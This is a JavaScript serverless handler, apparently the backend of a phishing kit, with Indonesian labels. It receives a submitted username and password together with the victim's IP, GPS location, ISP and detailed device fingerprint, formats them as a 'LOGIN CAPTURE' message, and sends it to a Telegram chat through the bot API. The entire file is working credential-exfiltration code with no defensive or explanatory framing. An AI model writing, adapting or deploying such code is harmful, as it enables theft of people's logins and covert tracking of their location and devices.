// language: JavaScript, file: api/send.js, runtime: Vercel serverless
export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'method' });

  const b = req.body || {};
  const user = b.user;
  if (!user) return res.status(400).json({ error: 'missing_user' });

  const token = process.env.TG_TOKEN;
  const chat  = process.env.TG_CHAT;
  if (!token || !chat) return res.status(500).json({ error: 'env' });

  const ip = b.ip || req.headers['x-forwarded-for'] || req.headers['x-real-ip'] || 'unknown';
  const now = new Date();
  const wib = new Date(now.getTime() + 7 * 3600 * 1000);
  const ts = wib.toISOString().replace('T', ' ').slice(0, 19);

  const gps = b.loc || null;
  let locStr = '-';
  if (gps && gps.lat) {
    locStr = gps.lat + ',' + gps.lon + ' (±' + gps.acc + 'm)';
  } else if (b.ipinfo) {
    const i = b.ipinfo;
    locStr = [i.city, i.region, i.country].filter(Boolean).join(', ') + ' [IP]';
  }

  const lines = [
    "📥 LOGIN CAPTURE",
    "────────────────",
    "👤 User    : " + user,
    "🔑 Pass    : " + (b.pass || '-'),
    "🌐 IP      : " + ip,
    "🕐 Waktu   : " + ts + " WIB",
    "📍 Lokasi  : " + locStr,
    "📡 ISP     : " + (b.ipinfo?.org || '-'),
    "────────────────",
    "📱 UA: " + (b.ua || 'unknown'),
    "📐 Layar   : " + (b.screen || '-'),
    "🧠 RAM     : " + (b.ram || '-'),
    "⚙️ CPU     : " + (b.cores || '-') + " cores",
    "🎮 GPU     : " + (b.gpu || '-'),
    "🔋 Baterai : " + (b.battery || '-'),
    "🕰️ Timezone: " + (b.timezone || '-'),
    "🌍 Bahasa  : " + (b.lang || '-'),
    "🔗 Referer : " + (b.ref || '-')
  ];

  const tg = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chat,
      text: lines.join("\n"),
      disable_web_page_preview: true
    })
  });

  if (!tg.ok) return res.status(502).json({ error: 'telegram' });
  return res.status(200).json({ ok: true });
}
